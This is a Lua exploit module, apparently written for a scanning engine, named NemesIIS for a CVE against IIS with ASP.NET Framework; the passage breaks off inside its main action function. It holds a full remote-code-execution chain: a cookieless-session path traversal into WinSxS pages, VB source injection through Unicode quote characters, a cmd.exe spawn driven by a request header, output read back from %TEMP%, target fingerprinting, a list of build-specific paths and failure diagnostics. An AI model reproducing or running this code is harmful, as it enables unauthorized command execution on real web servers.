-- NemesIIS -- CVE-2026-142748
--
-- Universal technique only: cookieless "/(X(A))/" session + "..." traversal into
-- a WinSxS copy of the ASP.NET Web Administration Tool default.aspx.
--
-- The engine hands the action a table with exactly two fields, ip and port, and
-- calls test() with no arguments, so the command table, verbosity and every
-- other knob are constants here. The transport is settled once by
-- determine_transport() against the site root and never guessed from the port.
--
-- The first command in COMMANDS doubles as the vulnerability probe: the
-- candidate that compiles is pinned, and every remaining command then runs
-- against that one path in a single gathered wave.
--
-- READ switches between collecting the output and firing blind. Blind mode
-- drops the redirection and the end marker from the command line and skips the
-- read request; the injected payload itself is identical either way.
--
-- Payload generation and URL encoding follow the reference implementation 1:1.
--
-- Chain:
--   Gadget A  legacy .NET Framework path handling treats "..." as "..", while
--             FileUtil.IsSuspiciousPhysicalPath() degrades to a weak "\.." test
--             once the physical path exceeds 259 characters (or holds a colon).
--   Gadget B  aspnet_filter.dll mishandles the savedQuery pointer for a cookieless
--             "/(X(A))/" session: everything after "/..?" is counted into the
--             path, smuggling "\..\.." into PathInfo while Request.Path
--             normalises to "/" and skips the colon and length checks.
--   Gadget C  VBCodeGenerator.GenerateLinePragmaStart() writes the physical path
--             into #ExternalSource("...") without escaping it; the Unicode quote
--             U+201D closes the string early and injects VB. The injected
--             Shared Sub New runs before ASP.NET throws its "leading .." exception.
--
-- The page is chosen from WinSxS because that copy is DCS-compressed, carries no
-- language directive and is therefore compiled as VB.NET.

local log_debug = logger.core_logger_debug
local log_info  = logger.core_logger_info
local log_error = logger.core_logger_error
local log_sui   = logger.core_logger_sui

-- --------------------------------------------------------------------------
-- Constants
-- --------------------------------------------------------------------------

local LS = "\226\128\168"  -- U+2028 LINE SEPARATOR: VB line break, legal in a file name
local LQ = "\226\128\156"  -- U+201C: opens a VB string literal, legal in a file name
local RQ = "\226\128\157"  -- U+201D: closes it, same

local END_MARKER = "NEMESIIS-END"
local OUT_FILE   = "o"   -- stdout inside %TEMP%
local ERR_FILE   = "e"   -- stderr inside %TEMP%

local CMD_HEADER = "X-C" -- carries the command line; a header has no character limit

-- COMMANDS[1] is also the probe: it must be cheap and produce output.
local COMMANDS = {
    "whoami /all",
    "hostname",
    "ver",
    "dir C:\\inetpub",
}

local READ         = true   -- false = blind: spawn only, no redirection, no read request
local VERBOSE      = true
local BASE_PATH    = "/"
local READ_RETRIES = 3
local READ_DELAY   = 0.25
local BATCH        = 8      -- candidates in flight per wave

-- http.sys UrlSegmentMaxLength default, counted in CHARACTERS. The injected
-- fragment is one URL path segment; a longer one is rejected with 400 Invalid
-- URL before IIS or ASP.NET ever see it. Counting characters and not bytes
-- matters: LS/LQ/RQ are one character but three UTF-8 bytes each.
local MAX_SEGMENT_DEFAULT = 260

local DOTS_DEFAULT = 8      -- "..." segments; must be >= the depth from webroot to C:\

local PATHINFO_PAD = string.rep("s", 42) -- fake directory that pairs with the ".." in PathInfo
local PATHINFO_QUERY = "?x"              -- placeholder query so the "?" starts a real query

local WINSXS_PREFIX = "Windows/WinSxS/"

-- Only characters that may stay literal in a URL path; everything else is
-- percent-encoded. '/', '?', '\\', '#', '"' and space are deliberately absent --
-- they would break path segmentation or the VB source.
local _SAFE = {}
for ch in ("abcdefghijklmnopqrstuvwxyz"
    .. "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    .. "0123456789"
    .. "-._~!$'()*+,;=:@&"):gmatch(".") do
    _SAFE[ch:byte()] = true
end

-- --------------------------------------------------------------------------
-- Nonce
-- --------------------------------------------------------------------------

-- Seeded once at load and advanced by a counter. Reseeding on every call with
-- os.time() plus a CPU-clock fraction hands out the same value over and over,
-- which silently kills every retry: a repeat request lands on an already
-- compiled virtual path where Shared Sub New never runs again.
if os and os.time then
    math.randomseed(os.time())
end
local nonce_seq = 0

local function make_nonce()
    nonce_seq = nonce_seq + 1
    local base = (os and os.time) and os.time() or 1
    return string.format("%08x", math.floor((base * 31 + nonce_seq * 7919) % 0x7fffffff))
end

-- --------------------------------------------------------------------------
-- Encoding
-- --------------------------------------------------------------------------

-- Percent-encode a VB fragment byte by byte. Multi-byte UTF-8 bytes are all
-- >= 0x80 and therefore never in the safe set, so each one becomes its own
-- %XX -- exactly what the reference encoder does with the UTF-8 bytes.
local function pct(text)
    local out = {}
    for i = 1, #text do
        local b = text:byte(i)
        if _SAFE[b] then
            out[#out + 1] = string.char(b)
        else
            out[#out + 1] = ("%%%02X"):format(b)
        end
    end
    return table.concat(out)
end

-- Characters, not bytes: one per lead byte, continuation bytes do not count.
local function char_len(text)
    local n = 0
    for i = 1, #text do
        local b = text:byte(i)
        if b < 0x80 or b > 0xBF then
            n = n + 1
        end
    end
    return n
end

local function check_segment(text)
    for _, bad in ipairs({ "/", "?", "\\", "\r", "\n", "\0" }) do
        if text:find(bad, 1, true) then
            error(("payload contains forbidden character %q"):format(bad))
        end
    end
    if text:find('"', 1, true) then
        error("payload contains an ASCII double quote")
    end
end

-- --------------------------------------------------------------------------
-- VB payload
-- --------------------------------------------------------------------------

-- Returns the decoded VB lines. "spawn" starts cmd.exe, "read" writes %TEMP%\o
-- and %TEMP%\e back to the client. The leading colon is required by the
-- universal technique: it forces the weak "suspicious path" branch.
-- source = "header" for real runs, "env" for local verification only.
local function payload_lines(kind, source)
    local head = ":" .. RQ .. ",1)"
    local body

    if kind == "spawn" then
        -- CreateProcess only, no ShellExecute: a hardened worker without PATH
        -- answers "File not found." to ShellExecute. UseShellExecute=False
        -- makes CreateProcess search System32 directly.
        -- The segment has no room left for WriteFile+End, so the output is
        -- collected by the following "read" request.
        local cmd_expr
        if source == "env" then
            cmd_expr = "System.Environment.GetEnvironmentVariable(" .. LQ .. "NC" .. RQ .. ")"
        else
            cmd_expr = "HttpContext.Current.Request.Headers(" .. LQ .. CMD_HEADER .. RQ .. ")"
        end
        body = {
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("
                .. LQ .. "cmd" .. RQ .. "," .. cmd_expr .. ")"
                .. "With{.UseShellExecute=False}).WaitForExit()",
        }
    elseif kind == "read" then
        -- Both files are read back; End is required or the exception discards
        -- the buffer.
        body = {
            "Dim r=HttpContext.Current.Response",
            "Dim t=System.IO.Path.GetTempPath",
            "r.WriteFile(t & " .. LQ .. OUT_FILE .. RQ .. ")",
            "r.WriteFile(t & " .. LQ .. ERR_FILE .. RQ .. ")",
            "r.End",
        }
    else
        error(("unknown payload kind %q"):format(tostring(kind)))
    end

    local lines = { head, "#If P=0", "End Sub", "Shared Sub New" }
    for i = 1, #body do
        lines[#lines + 1] = body[i]
    end
    lines[#lines + 1] = "End Sub"
    lines[#lines + 1] = "Sub R(__ctrl)"
    lines[#lines + 1] = "#Const P=1"
    lines[#lines + 1] = "#EndIf"
    return lines
end

local function payload_text(kind, source)
    return table.concat(payload_lines(kind, source), LS)
end

-- --------------------------------------------------------------------------
-- Request path
-- --------------------------------------------------------------------------

-- The injected URL segment: payload, line separator, a single quote that
-- comments out whatever the generator appends, and the nonce. The nonce also
-- keeps the virtual path unique, because Shared Sub New runs only once.
local function make_segment(body, nonce)
    local segment = body .. LS .. "'" .. nonce
    check_segment(segment)
    return segment
end

local function assert_segment(segment, limit)
    limit = limit or MAX_SEGMENT_DEFAULT
    local n = char_len(segment)
    if n > limit then
        return false, ("injected segment is %d characters, over the %d limit. http.sys"
            .. " UrlSegmentMaxLength defaults to 260 and answers 400 before IIS or ASP.NET."
            .. " Shorten the payload or raise the limit if the registry value was changed"
            .. " on the target."):format(n, limit)
    end
    return true
end

-- Universal technique: cookieless session + colon + "..." traversal to a
-- WinSxS page. target_rel is relative to C:\ and uses '/'.
local function build_path_universal(target_rel, base_path, body, nonce, dots, max_segment)
    dots = dots or DOTS_DEFAULT
    local segment = make_segment(body, nonce)
    local ok, err = assert_segment(segment, max_segment)
    if not ok then
        return nil, err
    end

    -- The number of "\.." in PathInfo must equal the number of segments before
    -- normalisation so Request.Path reduces to "/" (skipping the colon check),
    -- while PathInfo's own reduction throws -- after compilation.
    local components = 0
    for _ in target_rel:gmatch("[^/]+") do
        components = components + 1
    end
    local pathinfo_depth = 1 + dots + components + 1

    local base = (base_path or "/"):gsub("/+$", "")

    return base
        .. "/(X(A))/" .. pct(segment)
        .. string.rep("/...", dots) .. "/" .. target_rel
        .. "/" .. PATHINFO_PAD
        .. "/..?" .. string.rep("\\..", pathinfo_depth)
        .. PATHINFO_QUERY
end

-- --------------------------------------------------------------------------
-- Transport and fingerprint
-- --------------------------------------------------------------------------

local function has_iis_and_aspnet(response)
    -- Isolate the HTTP headers block (before the blank line)
    local headers = response:match("^(.-)\r?\n\r?\n") or response
    headers = headers:lower()

    -- Check for IIS marker
    local has_iis = headers:find("\nserver:%s*microsoft%-iis", 1) ~= nil

    -- Check for ASP.NET markers (headers or session/antiforgery cookies)
    local has_aspnet = headers:find("\nx%-powered%-by:[^\r\n]*asp%.net", 1) ~= nil
        or headers:find("\nx%-aspnet%-version:", 1) ~= nil
        or headers:find("\nx%-aspnetmvc%-version:", 1) ~= nil
        or headers:find("\nset%-cookie:[^\r\n]*asp%.net_sessionid=", 1) ~= nil
        or headers:find("\nset%-cookie:[^\r\n]*%.aspnetcore%.", 1) ~= nil
        or headers:find("\nset%-cookie:[^\r\n]*__requestverificationtoken=", 1) ~= nil

    return has_iis and has_aspnet
end

-- One plain GET of the site root, over the transport asked for.
-- Returns the raw response, or nil and the reason it did not arrive.
local function probe_root(ip, port, use_tls)
    local sock, err = tcp.connect(ip, port)
    if not sock then
        return nil, err
    end

    if use_tls then
        local ok, tls_err = sock:start_tls(ip, false)
        if not ok then
            sock:close()
            return nil, tls_err
        end
    end

    local request = "GET / HTTP/1.1\r\nHost: " .. ip .. "\r\nConnection: close\r\n\r\n"
    local sent, write_err = sock:write(request)
    if not sent then
        sock:close()
        return nil, write_err
    end

    local response, read_err, _, partial = sock:read()
    -- A close can hand back a trailing partial; keep it whatever the code says.
    if not response and partial and #partial > 0 then
        response = partial
    end
    sock:close()

    if not response or response == "" then
        return nil, read_err or "empty response"
    end

    if not response:match("^HTTP/%d%.%d %d%d%d") then
        return nil, "no HTTP status line"
    end

    return response
end

-- Settles the transport once, before anything else touches the target: TLS
-- first, plain HTTP if the handshake does not come through.
--
-- tls is true or false -- compare it against nil, never for truthiness, or the
-- plain result is lost. Returns tls, root response, nil; or nil, nil, error.
local function determine_transport(ip, port)
    local response, tls_err = probe_root(ip, port, true)
    if response then
        return true, response, nil
    end

    log_debug("nemesiis: TLS probe to %s:%d failed: %s; retrying in plain HTTP",
        ip, port, tostring(tls_err))

    local plain_err
    response, plain_err = probe_root(ip, port, false)
    if response then
        return false, response, nil
    end

    return nil, nil, ("TLS: %s; plain HTTP: %s")
        :format(tostring(tls_err), tostring(plain_err))
end

-- --------------------------------------------------------------------------
-- HTTP
-- --------------------------------------------------------------------------

-- tcp.sleep yields to the loop, so a delay suspends only this coroutine and the
-- other candidates in the wave keep their sockets moving. The old os.clock()
-- spin blocked the whole scheduler for the duration.
--
-- Falls back to the spin only if the engine predates tcp.sleep; it is still
-- valid there because pause() is only ever reached from inside a coroutine.
local have_sleep = type(tcp.sleep) == "function"

local function pause(seconds)
    seconds = seconds or 0
    if seconds <= 0 then return end

    if have_sleep then
        -- returns true, or nil/msg/code if the timer could not be armed
        local ok, err = tcp.sleep(math.floor(seconds * 1000 + 0.5))
        if not ok then
            log_debug("nemesiis: sleep failed: %s", tostring(err))
        end
        return
    end

    coroutine.yield()
    if not os or not os.clock then return end
    local deadline = os.clock() + seconds
    repeat until os.clock() >= deadline
end

local function dechunk(body)
    local out, rest = {}, body
    while #rest > 0 do
        local nl = rest:find("\r\n", 1, true)
        if not nl then return body end
        local line = rest:sub(1, nl - 1)
        local size = tonumber((line:gsub(";.*$", "")), 16)
        if not size then return body end
        if size == 0 then return table.concat(out) end
        local after = rest:sub(nl + 2)
        out[#out + 1] = after:sub(1, size)
        rest = after:sub(size + 3)
    end
    return table.concat(out)
end

local function build_request(ip, port, path, headers)
    local hostheader = ip
    if port ~= 80 and port ~= 443 then
        hostheader = ip .. ":" .. tostring(port)
    end
    local lines = {
        "GET " .. path .. " HTTP/1.1",
        "Host: " .. hostheader,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    }
    for name, value in pairs(headers or {}) do
        lines[#lines + 1] = name .. ": " .. value
    end
    return table.concat(lines, "\r\n") .. "\r\n\r\n"
end

local function http_request(ctx, path, headers)
    local sock, err = tcp.connect(ctx.ip, ctx.port)
    if not sock then
        return nil, err or "connect failed"
    end

    if ctx.tls then
        -- second argument is verify; the trust store is the one loaded at module init
        local ok, terr = sock:start_tls(ctx.ip, false)
        if not ok then
            sock:close()
            return nil, terr or "start_tls failed"
        end
    end

    local sent, werr = sock:write(build_request(ctx.ip, ctx.port, path, headers))
    if not sent then
        sock:close()
        return nil, werr or "write failed"
    end

    local chunks = {}
    while true do
        local chunk, _, _, partial = sock:read()
        if chunk and #chunk > 0 then
            chunks[#chunks + 1] = chunk
        else
            -- A response truncated by the close arrives as a partial. Dropping
            -- it loses the tail of the body and looks exactly like an empty read.
            if partial and #partial > 0 then
                chunks[#chunks + 1] = partial
            end
            break
        end
    end
    sock:close()
    return table.concat(chunks)
end

-- A TLS handshake cut short by a middlebox and a reset connection are both
-- common; one retry normally gets through and must not end the whole run.
local function send_retry(ctx, path, headers, tries)
    tries = tries or 2
    local last
    for _ = 1, tries do
        local response, err = http_request(ctx, path, headers)
        if response then
            return response
        end
        last = err
    end
    return nil, last
end

local function split_response(raw)
    local sep = raw:find("\r\n\r\n", 1, true)
    local head, body
    if sep then
        head, body = raw:sub(1, sep - 1), raw:sub(sep + 4)
    else
        head, body = raw, ""
    end
    if head:lower():find("transfer%-encoding: chunked", 1) then
        body = dechunk(body)
    end
    return head, body
end

-- Split the response body on the end marker and return what precedes it
-- (stdout) and what follows it (stderr).
--
-- The marker must be searched PLAINLY. Interpolated into a pattern, its '-'
-- turns into the lazy quantifier, so "NEMESIIS-END" compiles to "NEMESIIS*?END"
-- and never matches the literal hyphen -- the read then reports "no output"
-- on a perfectly good 200.
local function split_marker(body)
    local idx = body:find(END_MARKER, 1, true)
    if not idx then
        return nil
    end
    return body:sub(1, idx - 1), body:sub(idx + #END_MARKER)
end

-- --------------------------------------------------------------------------
-- Command line
-- --------------------------------------------------------------------------

-- The whole redirection happens on the target: '>' and '\' are unrestricted in
-- a header value. stdout and stderr go to two separate files because several
-- EDRs reject "2>&1" as a webshell signature.
--
-- Blind mode: nothing collects the output, so neither the redirection nor the
-- end marker is appended. The payload itself is unchanged.
local function build_cmdline(command)
    if not READ then
        return "/c (" .. command .. ")"
    end

    local redirect = " > %TEMP%\\" .. OUT_FILE
        .. " 2> %TEMP%\\" .. ERR_FILE

    return "/c (" .. command .. ")" .. redirect
        .. " & echo " .. END_MARKER .. ">>%TEMP%\\" .. OUT_FILE
end

-- --------------------------------------------------------------------------
-- Diagnostics
-- --------------------------------------------------------------------------

-- A detailed IIS error page names the module that refused the request, which is
-- worth more than the status code, so look for it first.
local function diagnose(status, body)
    body = body or ""
    status = status or ""

    if body:find("IpRestrictionModule", 1, true) then
        return "the target enforces IP restrictions: IpRestrictionModule answers 0x80070005 (E_ACCESSDENIED)"
            .. " in BeginRequest, so the request never reached ASP.NET. Run from an allowed network or get"
            .. " the source address whitelisted."
    end
    if body:find("RequestFilteringModule", 1, true) then
        return "RequestFilteringModule refused the request: extension or path blocked by requestFiltering"
            .. " (fileExtensions, hiddenSegments, denyUrlSequences)."
    end
    if body:find("UrlAuthorizationModule", 1, true) then
        return "UrlAuthorizationModule refused the path (authorization rules in web.config)."
    end
    if body:find("CustomErrorModule", 1, true) or body:find("httpErrors", 1, true) then
        return "httpErrors/customErrors rewrote the response, the original status is not visible."
    end

    if status:find("302", 1, true) then
        return "302: redirect. A login page means the path needs authentication, and compilation happens"
            .. " after AuthorizeRequest; an error page means the file was not found, usually because the"
            .. " application targets >= 4.6.2 and legacy path handling is off."
    end
    if status:find("400", 1, true) then
        return "400: refused by http.sys or ASP.NET. Likely targetFramework >= 4.6.2, a lowered"
            .. " maxUrlLength, or not an ASP.NET Framework site."
    end
    if status:find("404", 1, true) then
        return "404: the traversal did not land on a real page. The WinSxS directory name probably does"
            .. " not match this build (dir C:\\Windows\\WinSxS\\*aspnet_webadmin* on the target)."
    end
    if status:find("500", 1, true) then
        return "500: the page was parsed but compiling or running the payload failed, or the host is patched."
    end
    if status:find("403", 1, true) then
        return "403: refused by IIS itself, check requestFiltering and WAF rules."
    end
    return "no hit; rerun with verbose to see the raw response."
end

-- --------------------------------------------------------------------------
-- Execution
-- --------------------------------------------------------------------------

local function build_target_rel(name)
    return WINSXS_PREFIX .. name .. "/default.aspx"
end

-- Second request of a candidate: pull %TEMP%\o and %TEMP%\e back.
-- Returns true, stdout, stderr on success; false, status, body otherwise, so
-- the caller reports the READ status and not the spawn's.
local function read_back(ctx, target_rel, read_body)
    local last_status, last_body = "", ""

    for _ = 1, READ_RETRIES do
        local path, perr = build_path_universal(target_rel, BASE_PATH,
            read_body, make_nonce(), DOTS_DEFAULT, MAX_SEGMENT_DEFAULT)
        if not path then
            return false, "build", tostring(perr)
        end

        local raw, err = send_retry(ctx, path, nil)
        if not raw then
            last_status, last_body = tostring(err), ""
        else
            local head, body = split_response(raw)
            local status = head:match("^([^\r\n]*)") or ""
            last_status, last_body = status, body

            if VERBOSE then
                log_debug("nemesiis: read %s body[%d]: %s", status, #body,
                    (body:sub(1, 200):gsub("%c", " ")))
            end

            local stdout, rest = split_marker(body)
            if stdout then
                stdout = stdout:gsub("[\r\n]+$", "")
                rest = (rest or ""):gsub("^[\r\n]+", "")
                rest = rest:gsub("[\r\n]+$", "")
                return true, stdout, rest
            end

            -- Only a 200 can be retried usefully; anything else means the path
            -- itself did not resolve and another round changes nothing.
            if not status:find(" 200 ", 1, true) then
                break
            end
        end

        pause(READ_DELAY)
    end

    return false, last_status, last_body
end

-- One command against one pinned path: spawn, then read when the page compiled.
-- Returns (true, stdout, stderr, status) or (false, kind, status, body) where
-- kind is "build" | "transport" | "status" | "read".
local function runner(ctx, target_rel, spawn_body, read_body, cmdline)
    local path, perr = build_path_universal(target_rel, BASE_PATH,
        spawn_body, make_nonce(), DOTS_DEFAULT, MAX_SEGMENT_DEFAULT)
    if not path then
        return false, "build", perr
    end

    local raw, err = send_retry(ctx, path, { [CMD_HEADER] = cmdline })
    if not raw then
        return false, "transport", tostring(err)
    end

    local head, body = split_response(raw)
    local status = head:match("^([^\r\n]*)") or "(no response)"

    if VERBOSE then
        log_debug("nemesiis: %s", head)
        log_debug("nemesiis: body[%d]: %s", #body, (body:sub(1, 600):gsub("%c", " ")))
    end

    -- Only 200 and 500 mean the page was compiled: on 500 the "leading .."
    -- exception fires after the process already ran.
    if not (status:find(" 200 ", 1, true) or status:find(" 500 ", 1, true)) then
        return false, "status", status, body
    end

    -- Blind mode: the process was started, there is nothing to collect.
    if not READ then
        return true, "", "", status
    end

    local ok, out, errout = read_back(ctx, target_rel, read_body)
    if ok then
        return true, out or "", errout or "", status
    end
    return false, "read", tostring(out or "read failed"), tostring(errout or "")
end

-- The whole command table against the path that already compiled: one
-- coroutine per command, one gather, results printed in table order.
-- Returns how many of them produced output.
local function run_commands(ctx, target_rel, from_index)
    local spawn_body = payload_text("spawn")
    local read_body = payload_text("read")

    local pending = {}
    for idx = from_index, #COMMANDS do
        local command = COMMANDS[idx]
        local task, serr = tcp.spawn(coroutine.create(function()
            return runner(ctx, target_rel, spawn_body, read_body, build_cmdline(command))
        end))
        if task then
            pending[#pending + 1] = { task = task, command = command }
        else
            log_error("nemesiis: %s: spawn failed (%s)", command, tostring(serr))
        end
    end

    local results
    if #pending > 0 then
        local handles = {}
        for k = 1, #pending do
            handles[k] = pending[k].task
        end
        results = tcp.gather(handles)
    end

    local done = 0
    for k = 1, #pending do
        local command = pending[k].command
        local r = results and results[k]
        local v = (r and r.ok) and r.values or nil

        if v and v[1] == true then
            done = done + 1
            local out, errout = v[2] or "", v[3] or ""
            log_sui("$ %s\n%s", command,
                out ~= "" and out or (READ and "(no output)" or "(spawn only)"))
            if errout ~= "" then
                log_sui("stderr:\n%s", errout)
            end
        else
            local why = "no result"
            if v then
                why = tostring(v[3] or v[2] or "failed")
            elseif r and r.error then
                why = tostring(r.error)
            end
            log_error("nemesiis: %s: %s", command, why)
        end
    end

    return done
end

local function report_failure(status, tried, viable, body)
    if viable == 0 then
        log_error("nemesiis: none of the %d candidates reached compilation (last status: %s)",
            tried, status ~= "" and status or "(no response)")
        log_error("nemesiis: %s", diagnose(status, body))
        return
    end

    -- Compilation happened and the process ran; whatever went wrong is on the
    -- read side, so diagnose THAT response, not the spawn's.
    log_error("nemesiis: the page compiled and the command ran, but the output did not come back (read=%s)",
        status ~= "" and status or "(no response)")
    log_error("nemesiis: %s", diagnose(status, body))
    if status:find(" 200 ", 1, true) then
        log_error("nemesiis: a 200 with an empty body means %TEMP% is not writable or the pool recycled;"
            .. " a 404 means the read path itself did not resolve.")
    end
end

-- --------------------------------------------------------------------------
-- Runtime entry points
-- --------------------------------------------------------------------------

local function portrule(port)
    return port == 80 or port == 443 or port == 5000 or port == 5001
        or port == 8000 or port == 8080 or port == 8081 or port == 8181
        or port == 8443 or port == 8888 or port == 9000 or port == 9443
end

-- WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
-- DCS-compressed file without a language directive, so ASP.NET compiles it as
-- VB.NET. The directory name depends on the .NET Framework build, the Windows
-- version and the architecture. A 64-bit Windows carries the x86 component as
-- well, so the amd64 and ARM64 names come last, as a fallback.
local WINSXS_DIRS = {
    -- x86. Windows Server 2019 and 2016, in-box .NET Framework
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  -- 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  -- 2016, 4.6.2
    -- Windows Server 2022, in-box .NET Framework 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    -- Windows Server 2025, in-box 4.8.1; Windows 11 LTSC 2024 carries the same component
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    -- Windows 11, in-box 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    -- Offline installers on Windows 10 / Server 2016 and later
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  -- 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  -- 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  -- 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  -- 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  -- 4.6.2
    -- Offline installers on Windows 8.1 / Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  -- 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  -- 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  -- 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  -- 4.6.2
    -- Offline installers on Windows 8 / Server 2012
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  -- 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  -- 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  -- 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  -- 4.6.2
    -- amd64, the same builds
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",  -- 2019, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",  -- 2016, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",  -- 2022, 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",  -- 2025, 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  -- Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  -- 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",  -- 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",  -- 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",  -- 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",  -- 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",  -- 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",  -- 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",  -- 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",  -- 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",  -- 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",  -- 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",  -- 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",  -- 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",  -- 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",  -- 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",  -- 4.6.2
    -- ARM64: Windows 11 on ARM64 (in-box 4.8.1) and the 4.8.1 offline installer
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
}

-- target: { ip = string, port = integer } -- that is all the engine pushes
local function action(target)
    local ip, port = target.ip, target.port
    if not ip or not port then
        log_error("nemesiis: action needs ip and port")
        return
    end

    local tls, root, terr = determine_transport(ip, port)
    if tls == nil then
        log_debug("nemesiis: %s:%d: no transport answered (%s)", ip, port, tostring(terr))
        return
    end

    if not has_iis_and_aspnet(root) then
        log_debug("nemesiis: %s:%d: not confirmed as IIS with ASP.NET over %s",
            ip, port, tls and "TLS" or "plain HTTP")
        return
    end

    local ctx = { ip = ip, port = port, tls = tls }
    local spawn_body = payload_text("spawn")
    local read_body = payload_text("read")
    local probe_cmdline = build_cmdline(COMMANDS[1])

    -- The limit does not depend on the directory name, so it is checked once
    -- for each payload instead of once per candidate. Both must fit.
    for _, payload in ipairs({ { "spawn", spawn_body }, { "read", read_body } }) do
        local fits, ferr = assert_segment(make_segment(payload[2], "00000000"), MAX_SEGMENT_DEFAULT)
        if not fits then
            log_error("nemesiis: %s payload: %s", payload[1], ferr)
            return
        end
    end

    log_info("nemesiis: target %s:%d over %s", ip, port, tls and "TLS" or "plain HTTP")
    log_info("nemesiis: probe command %s", COMMANDS[1])

    local names = WINSXS_DIRS
    local rejects, forbidden, dead = 0, 0, 0
    local tried, viable = 0, 0
    local last_status, last_body = "", ""
    local found_rel, out, errout = nil, "", ""
    local i, stop = 1, false

    -- Each path is its own task, run in waves: enough overlap to hide latency,
